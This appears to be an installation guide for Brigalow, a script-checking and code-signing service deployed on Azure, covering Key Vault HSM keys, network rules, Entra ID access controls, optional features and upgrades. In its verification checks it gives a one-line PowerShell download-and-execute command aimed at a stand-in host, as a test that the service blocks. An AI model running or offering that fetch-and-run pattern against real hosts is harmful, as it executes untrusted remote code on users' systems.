# What you're installing

Brigalow checks PowerShell scripts and signs the ones that pass. If you turn them on, it also takes Office files with macros, and Windows programs and installers. A person has to approve every one of those. On Azure it runs in your own subscription, in an Australian region, and uses Microsoft Entra ID for sign-in.

![What the templates create in Azure](diagrams/azure.png)

| Azure service | What it does here | Size in our template |
|---|---|---|
| **Container Apps** | Runs Brigalow's website and API | One copy, 0.5 CPU, 1 GB of memory |
| **Container Instances** | Scans each upload, and runs scripts, in a throwaway sandbox | 2 CPU, 4 GB, for a few minutes per upload. The Windows sandbox, if you turn it on, takes about six minutes a script |
| **Key Vault Premium** | Holds the signing keys in an HSM, and every password | RSA 3072-bit keys that can't be exported |
| **Private endpoint** | The only way in to Key Vault | One |
| **Azure Database for PostgreSQL** | Keeps uploaded files, decisions and the audit log | Version 16, Burstable B1ms, 32 GB |
| **Container Registry** | Holds the Brigalow and sandbox images | Basic |
| **Log Analytics** | App logs, every use of the vault, and the audit table for Microsoft Sentinel | 30 days, up to 1 GB a day |
| **Data collection endpoint and rule** | The way in to the audit table, if you use Sentinel | One of each |
| **Virtual Network** | Keeps the database, vault and sandboxes private | Four subnets |
| **Managed identity** | How Brigalow signs in to Azure, with no password | Two: one for the website, one for database set-up jobs |

## What you'll have at the end

- A website your staff sign in to with their work account
- A signing key that has never existed outside the HSM
- Harmless scripts signed automatically, and risky ones sent to a reviewer
- An audit log, with a copy in Log Analytics if you want one
- Emails to reviewers and administrators, checks against threat lists, Office macros, and programs and installers, if you want them

## How long it takes

Allow about an hour, plus however long your certificate authority takes to issue one certificate. Creating the Azure resources takes 5 to 15 minutes of that.

# Plan it first

## Keep testing and production apart

![Keep testing and production apart](diagrams/azure-environments.png)

Install a test site first, and keep it. You'll use it to try upgrades and rehearse procedures.

::: danger
Never let production computers trust the test certificate. Anyone who can get a file signed on the test site could then run it in production.
:::

## Decisions to make before you start

| Decision | Our advice | Who decides |
|---|---|---|
| Region | Australia East, or Australia Southeast. The templates refuse any other | Platform team |
| Who can reach the site | List your office and VPN ranges. Nobody else can connect | Network team |
| Whether it's on the internet at all | On, but closed to everyone except the ranges you list. If your rules need it off the internet, choose that now, because it can't be changed later (section 5.3) | Network and security teams |
| Network range | Brigalow's own network uses `10.60.0.0/16`. If you'll connect it to a network that already uses that, choose another now with `--network` (section 5.3) | Network team |
| Certificate authority | Your organisation's own, often Microsoft's Active Directory Certificate Services. The *Administrator Guide*, guide 4, helps you choose and says what to ask for. Brigalow can't use every kind, so do the checks in section 9 before you install. A throwaway one is fine for a test site | Security team |
| Name on the certificate | What people will recognise, such as *Example Department Script Signing*. Windows also shows it when someone installs a signed program, so choose one that suits both | Security team |
| Timestamps | On. They keep signatures valid after the certificate expires. The service sees fingerprints only, but may be overseas | Security team |
| How many approvals | 1 to start | System owner |
| How long to keep uploads | Ask your records team. Brigalow keeps everything until you choose a period on its **Retention** page | Records team |
| Which SIEM | Microsoft Sentinel is the simplest on Azure | Security team |
| Email | A shared mailbox for Brigalow to send from | Exchange administrator |
| Threat lists | Any TAXII 2.1 feed you can join | Security team |
| Office macros | Off to start with. Turn them on at your test site and do the test in SOP 19 before you turn them on in production | Security team |
| Programs and installers | Off to start with. First decide who'll review them, and how they'll check where a file came from. Plan for App Control too, because Windows doesn't check a program's signature without it. SOP 20 has the steps | Security team |

## Which signing service

| | Key Vault HSM key (default) | Azure Artifact Signing (optional) |
|---|---|---|
| Where it signs | Australia | Overseas. Japan East is the closest region |
| What signing sends outside Australia | Nothing, unless you add timestamps | Fingerprints, never files |
| Certificate | From your own authority. You renew it | From Microsoft, replaced about once a day |
| Works with `AllSigned` | Yes | Not practically |
| Works with App Control | Yes | Yes |

Choose the Key Vault key unless you have a particular reason not to.

## What drives the cost

Use the [Azure pricing calculator](https://azure.microsoft.com/pricing/calculator/) for current prices.

| Service | Charged for |
|---|---|
| Key Vault Premium | Each HSM key per month, plus a little per signature |
| PostgreSQL | The server, all the time, and its storage and backups |
| Container Apps | CPU and memory, all the time, because one copy always runs |
| Container Instances | Seconds used by each scan. Checking signed files again uses one container a day, and one for every 100 files after you rebuild the sandbox image |
| Container Registry | A daily rate for the size you choose |
| Log Analytics and Sentinel | Each GB collected, and keeping it past the included period |
| Private endpoint | Each hour it exists, plus a little for the data through it |

# How it's secured on Azure

## The network

![The network, and what may talk to what](diagrams/azure-network.png)

| From | To | Port | Allowed? |
|---|---|---|---|
| Your listed networks | Brigalow | 443 | Yes |
| Anywhere else | Brigalow | any | **No** |
| Brigalow | Sandbox subnet | 8088 | Yes |
| Anything else | Sandbox subnet | any | **No** |
| Sandbox | Anywhere, including the internet and Azure's own DNS and metadata services | any | **No** |
| Brigalow | Database | 5432, encrypted | Yes |
| Internet | Database | any | **No.** It has no public address |
| Brigalow | Key Vault, through its private endpoint | 443 | Yes |
| Internet | Key Vault | any | **No** |
| Brigalow | Entra ID, Azure, data collection endpoint | 443 | Yes |
| Brigalow | Microsoft Graph, your threat feeds, build systems and webhook, if you use them | 443 | Yes |
| Brigalow | The timestamp service, if you use one. HTTPS only | 443 | Yes |
| Brigalow | Anywhere else | any | Yes. The template doesn't limit it. A firewall can (section 11) |

## Azure permissions

![Who can do what in Azure](diagrams/azure-identity.png)

| Who | Role | On what |
|---|---|---|
| Brigalow | A custom role that can only read keys and sign | This vault only |
| Brigalow | Key Vault Secrets User | Each of its own passwords, one by one |
| Brigalow | AcrPull | This registry only |
| Brigalow | Azure Container Instances Contributor | The sandbox resource group only |
| Brigalow | A custom role that can only join containers to a subnet | The sandbox subnet only |
| Brigalow | Monitoring Metrics Publisher, if you add Sentinel | The data collection rule only |
| Brigalow | Application Mail.Send, if you add email. It's given in Exchange, not Azure | One mailbox only |
| Database set-up jobs | Key Vault Secrets User | The two database passwords only |
| Database set-up jobs | AcrPull | This registry only |
| People | None | Nobody is given a role that opens the vault |

Brigalow can use the signing key, but it can't change, copy or delete keys. Azure's ready-made **Key Vault Crypto User** role allows more than that, so the template makes a smaller one.

The template puts keys and passwords in through Azure Resource Manager, which can add them but can't read passwords back. That's why nobody needs access to what's inside.

## Where the passwords are

Every password is in Key Vault. The deployment tool makes them, so you never see, type or store one. There are two exceptions, and the tool asks you to type them: a threat feed's password, which its owner gives you, and a webhook's key, which the other system needs too.

| Password | Who can read it |
|---|---|
| Website's database login | Brigalow, and database set-up jobs |
| Database owner | Database set-up jobs only. The website can't |
| Fetching the sandbox image | Brigalow |
| Each threat feed | Brigalow |
| The webhook's key | Brigalow |

Everything else signs in as a managed identity and has no password: the vault, the audit log, email and the image registry. To replace the passwords, follow SOP 18.

# Before you start

You need:

- **Owner** on an Azure subscription. The templates assign roles, which Contributor can't do
- permission in Microsoft Entra ID to create an app registration and groups
- a certificate authority that can issue a code-signing certificate, or you can use a throwaway one for a test site. **Get its root certificate now,** because section 6.1 needs it. If you don't know who that is, start with the *Administrator Guide*, guide 4
- a computer with the Azure CLI, Python 3.10 or later, OpenSSL, Git and `curl`
- a copy of the repository. [Install the Entire command](https://docs.entire.com/installation), sign in with `entire login`, then run `entire repo clone et/jusso-dev/brigalow`

![Deployment, start to finish](diagrams/deploy-stages.png)

**Copy the commands from `docs/guides/azure-setup.md` in the repository, not from this document.** Long commands here can be split across lines. The file covers sections 5, 6, 8, 9, 12 and 13. Sections 10.4 to 10.6 are in `email.md` and `threat-lists.md` beside it. The commands in section 11 are only here.

Replace anything in angle brackets, such as `<subscription ID>`, along with the example names, *Example Department*, and the example network, `203.0.113.10/32`.

Run every command from the top folder of the repository, in one terminal window. They're written for macOS or Linux. On Windows, use Windows Subsystem for Linux. Azure Cloud Shell can't finish the job, because its address keeps changing and Brigalow only answers the networks you list. The Python that comes with macOS is too old, so install a newer one.

::: note
If your organisation separates these duties, sections 5, 6.1 and 8 need the platform team, sections 6.2 and 7 need the identity team, and section 9 needs a key custodian and your certificate authority.
:::

# Make the Azure resources

## Choose names and make a private folder

{{setup: 1. Choose names and make a private folder}}

| Name | What it is | Example |
|---|---|---|
| `S` | Subscription ID | From `az account show` |
| `G` | Resource group. A second one ending in `-sandbox` is made later | `rg-brigalow` |
| `W` | Private folder on your computer | Made for you |

## Create the resources

{{setup: 2. Create the Azure resources}}

**Check it worked.** This should list a vault, a registry, a database, a virtual network, an identity, a Log Analytics workspace, a Container Apps environment and a few supporting items:

```bash
az resource list --subscription "$S" -g "$G" --query "[].{name:name, type:type}" -o table
```

## If the site mustn't be on the internet

Do this **instead of** the `deploy --stage azure` command above. Azure fixes both choices when it makes the network, so they can't be changed later:

```bash
deploy --stage azure --internal --network 10.61.0.0/16
```

`--internal` gives the site an address on its own private network and no other. `--network` is only needed if something you'll connect it to already uses `10.60.0.0/16`. It has to be a private range ending in `/16`.

Then your network team needs to do two things:

1. **Connect that network to yours,** with network peering, a VPN or ExpressRoute. It's called `brigalow-net`.
2. **Make the site's name work.** The tool makes a private DNS zone named after the site, with the right address in it. Link the zone to your own Azure networks. If you run your own DNS, forward that name to Azure instead. These show the name and the address:

   ```bash
   output() { az deployment group show --subscription "$S" -g "$G" -n brigalow --query "properties.outputs.$1.value" -o tsv; }
   output domain; output siteAddress
   ```

**Ask them to let your networks reach that one address, on port 443, and nothing else in `brigalow-net`.** A connected network could otherwise try Brigalow's database and key vault. Both still need a password or a role, but nobody else has a reason to knock.

From section 8 on, run the commands from a computer that's on your network, because the site won't answer anywhere else. Use your private ranges with `--allow`, such as `--allow 10.0.0.0/8`. People still sign in with Microsoft in their own browser, so their computers need to reach that. Build pipelines have to run on your network too, on your own agents.

These parts of Azure stay on the internet, and only accept people and systems with a role on them: the image registry, Azure's own management service, the logs, and the endpoint for Microsoft Sentinel if you use it.

## Build the images

{{setup: 3. Build the images}}

Azure does the building, so you don't need Docker. The first image takes six to eight minutes.

# Prepare the keys and connect Entra ID

## Make the signing keys

{{setup: 4. Prepare the keys and the sandbox}}

**Check it worked.** The key type should say `RSA-HSM`:

```bash
az resource show --subscription "$S" -g "$G" --namespace Microsoft.KeyVault --parent "vaults/$(output vaultName)" \
  --resource-type keys -n script-signing --query properties.kty -o tsv
```

## Connect Microsoft Entra ID

![How Entra ID groups become Brigalow roles](diagrams/entra-setup.png)

{{setup: 5. Connect Microsoft Entra ID}}

## If people are in many groups

Entra ID doesn't list the groups of anyone in more than about 200, so those people get no roles from groups. Big organisations often have some. Brigalow tells them why they can't get in, and the **Users** page says **In too many groups to list** beside their name.

- **For one or two people,** give them roles on the **Users** page. That works for every role except **Key custodian**.
- **For everyone,** have Entra ID send only the groups Brigalow uses:

  1. In the Microsoft Entra admin centre, open **Enterprise applications**, then **Brigalow**, then **Users and groups**. Add the four groups. This needs Entra ID P1.
  2. Then change what the app asks for:

     ```bash
     az ad app update --id "$APP" --set groupMembershipClaims=ApplicationGroup
     ```

  3. Ask someone from each group to sign in, and check their roles on the **Users** page.

::: warning
**People have to be in those groups directly.** With this setting, someone in a group that's inside one of the four gets no role. These steps come from Microsoft's documentation, and we haven't tested them ourselves, so try them on your test site first. To go back, use `SecurityGroup` in step 2.
:::

# Protect sign-in

Brigalow trusts Entra ID to decide who someone is, so the rules you set there matter as much as anything in Brigalow.

| Protection | Where | What to set |
|---|---|---|
| **Multi-factor authentication** | Conditional Access | Require it for the Brigalow app. Use phishing-resistant methods, such as passkeys, for administrators, approvers and custodians |
| **Managed computers only** | Conditional Access | Require a compliant device for the Brigalow app |
| **Temporary access** | Privileged Identity Management | Make people *eligible* for the administrator and custodian groups, for a few hours at a time, with a reason |
| **Regular review** | Access reviews | Check all four groups every three months |
| **Know when groups change** | Entra ID's audit log, sent to your SIEM | Alert when anyone joins the administrators, approvers or custodians group. Brigalow can't see these changes |

To add the first two:

1. In the Microsoft Entra admin centre, open **Conditional Access** and choose **New policy**.
2. Under **Users**, choose **All users**, and leave out your emergency access account. Don't choose only the Brigalow groups, because people can also be given roles inside Brigalow.
3. Under **Target resources**, choose the **Brigalow** app.
4. Under **Grant**, choose **Require authentication strength**, then **Phishing-resistant MFA**, and **Require device to be marked as compliant**. If some people can't use a passkey or a smart card yet, make a second policy for them with **Require multifactor authentication**, and never for administrators, approvers or custodians.
5. Set the policy to **Report-only** first. Check in the sign-in logs that it applies to people opening Brigalow, then turn it on.

These need Entra ID P1. Temporary access and access reviews need P2 or Entra ID Governance. Without them, security defaults still give you basic multi-factor authentication.

# Start Brigalow

{{setup: 6. Start Brigalow}}

## Options for the app stage

| Option | What it does |
|---|---|
| `--allow <range>` | Lets a network reach the site. Repeat it for each one. With none, the site isn't public at all |
| `--policies <auto>,<review>` | The names of the two signing policies. The default is `scripts-auto,scripts-review` |
| `--tsa <folder>` | Turns on timestamps |
| `--sentinel` | Sends the audit log to Log Analytics |
| `--email-from <mailbox>` | Sends email from that mailbox. Add `--time-zone` if you aren't on Sydney time |
| `--email-tenant <ID>`, `--email-app <ID>` | Needed only if the mailbox is in another tenant |
| `--threat-feeds <file>` | Compares uploads with threat lists |
| `--pipelines <file>` | Lets build pipelines you name sign in without a password (*Administrator Guide*, section 12) |
| `--macros` | Accepts Word, Excel and PowerPoint files with macros (section 10.7) |
| `--programs` | Accepts programs and installers: `.exe`, `.dll`, `.ocx` and `.msi` files (section 10.8) |
| `--without-review <choice>` | What can be signed with no person reading it: `nothing`, `plain` or `reports`. The command in section 8 has `nothing`, so a person reads every script to begin with. If it's never been set, it's `plain`. SOP 22 changes it |
| `--windows-sandbox` | Also tries scripts on Windows, when the Linux sandbox can't fully try them or a person has to read them. SOP 23 has the steps |
| `--turn-off <options>` | Says that you mean to leave out options you had last time. Use it once, then take it out |
| `--support-name`, `--support-email`, `--support-phone`, `--support-url` | Shows people where to get help, on every page |
| `--logo <file>` | Shows your organisation's logo on every page. A PNG or SVG file, 256 KB or less |
| `--webhook <address>` | Tells another system of yours when something happens. Store its key first, with `--stage webhook-key`. `docs/guides/webhooks.md` has the steps |
| `--webhook-events <list>` | Which events it gets. The default is all of them |
| `--artifact-signing <file>` | Adds Azure Artifact Signing |

::: danger
Every run of the `app` stage starts from nothing, so keep the full command in the `app-command` file, change it there, and always run it from there.

**If an option was there last time and isn't now, the command stops.** It says what you'd lose, and changes nothing. If you mean to turn something off, name it once with `--turn-off`, such as `--turn-off macros`, then take that out of the file again. The tool remembers what's on in `state.json`, in your private folder.

`--without-review` is the exception. It stays as it was until you choose again, so a missing option can't start signing scripts that people were meant to read.
:::

# Give the key a certificate

{{setup: 7. Give the script key a certificate}}

Then add the two signing policies.

{{setup: 8. Say who approves what}}

# Check it works

## Checks to do before you tell anyone

You need two accounts: one that can submit and one that can approve. Add them to the groups from section 6.2, or give them roles on Brigalow's **Users** page.

| Check | How | You should see |
|---|---|---|
| It's healthy | Open `/healthz` | `"status":"ok"` |
| Strangers are kept out | Open the site from a phone on mobile data | Access denied. With `--internal`, the page doesn't load |
| A person reads every script | Upload one that only prints text | **Needs review**, and "Your organisation has a person read every script" |
| A risky script waits | Upload `Restart-Service Spooler` | **Needs review** |
| You can't approve your own | Open it as the person who uploaded it | No approve button, and a reason why |
| Someone else can | Sign in as a different approver | It's signed after they approve |
| A rejection explains itself | Reject one with a reason | The author sees the reason, name and time |
| A dangerous script is blocked | Upload the test script below | **Blocked**, naming the line |
| Windows accepts it | Run a signed script on a computer that trusts your certificate | `Valid`, and it runs |
| Windows notices changes | Add a space to a signed script and check it | `HashMismatch` |
| The vault's log is recording | Wait 20 minutes after the install. In the workspace, choose **Logs** and run `AZKVAuditLogs` | Entries with addresses in Brigalow's own network. They start with `10.60.` unless you chose another with `--network` |

This is what a signed script looks like:

![A signed script, ready to download](images/signed.png)

This is what you see when you check it and run it on Windows 11:

![Windows says a signed script is valid, and runs it](../proof/group-policy/check-and-run.png)

This test script is safe, because the address doesn't exist, but Brigalow should block it:

```powershell
Invoke-Expression (Invoke-WebRequest "https://example.invalid/setup.ps1").Content
```

![A blocked script. The page names the line that caused it](images/blocked.png)

## Add timestamps

Without timestamps, every signature stops working when the certificate expires.

1. Choose a timestamp service that uses HTTPS and always signs with the same certificate. Sectigo's works. Microsoft's switches between several, so Brigalow refuses it.
2. Make a folder in `$W` with three files:

   | File | Contents |
   |---|---|
   | `url` | The service's HTTPS address |
   | `signer.pem` | The certificate it signs with |
   | `root.pem` | The root that certificate leads to |

   Each `.pem` holds one certificate and nothing else.
3. Add `--tsa "$W/<folder>"` to `$W/app-command` and run it.
4. Create two new policies with `"timestamp": "required"`, and add `--policies` with their names.

## Send the audit log to Microsoft Sentinel

![How audit entries reach Microsoft Sentinel](diagrams/azure-logging.png)

Brigalow signs in as its managed identity and sends each entry to a **data collection endpoint**. A **data collection rule** checks who's sending, then puts it in the table. There's no password or key.

1. Add `--sentinel` to `$W/app-command` and run it. This creates the endpoint, the rule and a table called `Brigalow_CL`, and gives only Brigalow permission to use the rule.
2. In the Azure portal, turn on Microsoft Sentinel for the workspace.
3. In Brigalow, open **Sentinel** and choose **Send a test entry**.
4. In the workspace, choose **Logs** and run:

   ```kusto
   Brigalow_CL | where Action == "siem.tested"
   ```

It can take a few minutes the first time.

![The Sentinel page once it's connected](images/siem.png)

## Send email

![How a reviewer hears about a script](diagrams/mail-flow.png)

{{email: Set it up in Azure}}

![The Email page once it's working](images/email.png)

## Send email from another tenant

{{email: When the mailbox is in another tenant}}

## Check scripts against threat lists

![How threat lists are used](diagrams/threat-flow.png)

{{threat-lists: Set it up in Azure}}

![The Threat lists page](images/threats.png)

## Accept Office files with macros

People can then upload Word, Excel and PowerPoint files, and a reviewer reads every macro before it's signed.

1. Add `--macros` to `$W/app-command` and run it. Leave it there.
2. On the **Users** page, check who can upload Office files. Anyone who could already upload every type of file can upload these too.

![The Scripts page when Office files are turned on](images/macro-scripts.png)

::: warning
We've tested signed files in Office 2024, and in Excel in Microsoft 365 Apps. Do the test in SOP 19 with your own version before anyone relies on it.
:::

## Accept programs and installers

People can then upload `.exe`, `.dll`, `.ocx` and `.msi` files of up to 50 MB each. They have to say where each one came from, and a reviewer decides on every one.

1. Add `--programs` to `$W/app-command` and run it. If you use `--macros`, keep that too.
2. On the **Users** page, check who can upload programs and installers. Anyone who could already upload every type of file can upload these too.
3. Do the test in SOP 20 before anyone relies on it.

![The Scripts page when Office files and programs are both turned on](images/program-upload.png)

::: warning
**Signing programs doesn't stop unsigned ones.** Windows doesn't check a program's signature by itself. In our test, unsigned and altered programs still ran until App Control was on. We saw the same on Windows Server 2025 and Windows 11.
:::

# Get ready for production

![A production design to aim for](diagrams/azure-production.png)

::: warning
**Nobody outside the project has tested Brigalow's security yet.** Arrange an independent test of your own set-up before you rely on it.
:::

::: warning
We've installed and tested the design in section 1. We haven't built the one in this picture. It shows what we'd aim for, and the table says which parts you'd need to add. Try it on your test site first.
:::

## Changes you can make now

Run these after the install. They work with the templates as they are.

**Keep database backups for longer:**

```bash
PG=$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("database_server") or sys.argv[2].split(".")[0])' "$W/state.json" "$(output databaseHost)"); echo "$PG"
az postgres flexible-server update --subscription "$S" -g "$G" -n "$PG" --backup-retention 35
```

**Remove the daily limit on logs, and keep them for a year.** With the limit on, Azure stops collecting for the rest of the day once it's reached:

```bash
az monitor log-analytics workspace update --subscription "$S" -g "$G" -n brigalow-logs --quota -1 --retention-time 365
```

**Allow only Australian regions,** with the built-in *Allowed locations* Azure Policy on the subscription.

::: note
Running `deploy --stage azure` again puts the template's own settings back, including the backup and log settings above. You don't need to run it for an ordinary upgrade.
:::

## Changes that need work on the templates

| Change | Why | What's involved |
|---|---|---|
| Private endpoint for the registry | It stops accepting connections from outside | Move it to the Premium size, add the endpoint and DNS zones, then turn off public access |
| Private link for Azure Monitor | The data collection endpoint stops accepting connections from outside. It already refuses anyone but Brigalow | Add the endpoint and workspace to an Azure Monitor Private Link Scope. This affects how everything on the network reaches Azure Monitor |
| Hub network and firewall | Everything goes through your usual controls | Peer the networks, and route outbound traffic through the firewall |
| Zone-redundant database | It survives the loss of one data centre | A General Purpose database, in a region with availability zones |
| Your security team's workspace | They already watch it | Deploy `sentinel.bicep` to that workspace |
| More database storage | A program can be 50 MB, and the template gives the database 32 GB. Brigalow keeps every upload unless you choose a period on its **Retention** page | Raise `storageSizeGB` in `main.bicep`. Azure can't make it smaller again |

## What to know about availability

Brigalow runs as **one copy**. It doesn't support two.

| If this happens | People will notice | Signed files already on computers |
|---|---|---|
| You upgrade or change a setting | Anyone partway through signing in has to start again | Keep working |
| The container stops | The site is down until Azure restarts it | Keep working |
| The database stops | The site is down | Keep working |
| The vault can't be reached | No new signatures. If Brigalow restarts in that time, it doesn't start until the vault is back. Azure keeps trying, and can take a few minutes to notice | Keep working |
| Entra ID is down | Nobody new can sign in | Keep working |

Computers never contact Brigalow to check a signature, so an outage stops new signatures and nothing else.

## Sign-off before real use

| Item | Done by | Date |
|---|---|---|
| Independent security review of this set-up | | |
| Real certificate loaded, and the test one not trusted anywhere in production | | |
| At least two administrators and two approvers | | |
| Conditional Access on, and tested | | |
| Nobody has a role that opens the vault, and alerts are set for changes to its roles and network | | |
| Backups set, and a restore practised (SOP 15) | | |
| Audit log reaching the SIEM (section 10.3), with alerts (*Administrator Guide*, guide 6) | | |
| Emergency key procedure read by everyone who'd do it (SOP 9) | | |
| If you'll sign programs, App Control on and tested on your own computers | | |
| Private folder kept where only Azure operators can change it, and other copies deleted | | |
| How long to keep uploads agreed with the records team | | |

# Finish, and come back later

## Finish the installation

{{setup: 9. Finish}}

## Open a working session

{{setup: Open a working session}}

# Upgrade

Always upgrade the test site first.

{{setup: Upgrading}}

**Check it worked:**

1. Open `/healthz`. It should say `"status":"ok"`.
2. Upload a harmless script. If a person reads every script, check that it's signed after someone approves it. Otherwise, check that it's signed by itself.
3. If you use Sentinel, check that its page says **Up to date**.
4. If you've turned on Office files or programs, check that the upload form on the **Scripts** page still offers them.

## If an upgrade goes wrong

If the new version doesn't start, Azure keeps the old one running. Fix the setting it's complaining about and run the command again. **If the upgrade changed the database, do that straight away,** because the old version can't start again once it stops. The messages are in Log Analytics:

```kusto
ContainerAppConsoleLogs
| where ContainerAppName == "brigalow"
| top 50 by TimeGenerated desc
| project TimeGenerated, Log
```

The command waits for the new version, and says so if it hasn't started after five minutes.

If the new version runs but isn't right, SOP 14 says how to go back. An older version refuses to start on a database that's been updated, so that can mean going back to a copy of the database too.

# Remove Brigalow

::: danger
This deletes the uploaded files, decisions and audit log. Download the audit log as evidence first, and check with your records team.
:::

1. If you're stopping for good, change your Windows computers first, in the order that *Take signing away again* gives in the *Administrator Guide*, guide 9. **Don't start with the certificate.** While `AllSigned` or App Control is on, taking it away stops every script and program you signed.
2. Delete both resource groups:

   ```bash
   az group delete --subscription "$S" -n "$G-sandbox"
   az group delete --subscription "$S" -n "$G"
   ```

3. In Entra ID, delete the **Brigalow** app registration and the four groups.

The vault can be recovered for 90 days after you delete it, and nobody can remove it for good before then. To install Brigalow again in that time, use a different resource group name, because the vault's name comes from it.

# When something goes wrong

{{setup: If something goes wrong}}

More problems that come up during an install:

| What you see | What to do |
|---|---|
| `AuthorizationFailed` in section 5 | You need **Owner**, because the template assigns roles |
| `Waiting for Azure to let` a job read its passwords | Nothing. A new permission can take a few minutes, and the tool tries again by itself |
| Your organisation's name is wrong on every page | In a working session (section 12), run `deploy --stage rename --organisation "The right name"`. It takes about a minute, nothing stops, and the audit log keeps both names. The name on the certificate is separate |
| `entra.json` has the wrong ID, or two roles with the same one | Nothing was changed. Making a group in section 6 failed, or one group was used twice. Look for the group in Entra ID, make it if it isn't there, then run the rest of that step again. Each role needs its own group |
| `--allow` isn't a range, or is part of a bigger one | Nothing was changed. A wrong number after the slash can let in far more than you meant. Write what the message suggests |
| `VaultAlreadyExists`, or a message about a deleted vault | You've installed in this resource group before. Use a different resource group name, or recover the old vault |
| `--work must be private (0700)` | Run `chmod 700 "$W"` |
| Loading the certificate returns 422 | The certificate isn't for this key, isn't for code signing, or has expired. Load the signing certificate first in the list. If the reply says what Brigalow can't check in the certificate, it can't use that authority (section 9) |
| Activating the key returns 409 | The certificates don't lead to `root.pem`. Load them again with every issuing certificate. If `root.pem` was wrong, replace it and run `app-command` first |
| Every script says **Couldn't finish** | Look in the sandbox resource group. The usual causes are a quota for Container Instances or a policy that blocks them. If it's empty, run `az provider register --subscription "$S" -n Microsoft.ContainerInstance --wait` |
| **Waiting to sign**, or "The timestamp service isn't available", on every file | The log names the server Brigalow tried. Use the query in section 13, and look for `host`. Then correct the `url` file you gave `--tsa`, and run `app-command` again |
| Every script waits for review | The checks are being careful. Try one that only prints text |
| Every Office file, program and installer waits for review | Nothing. A person always decides on those |
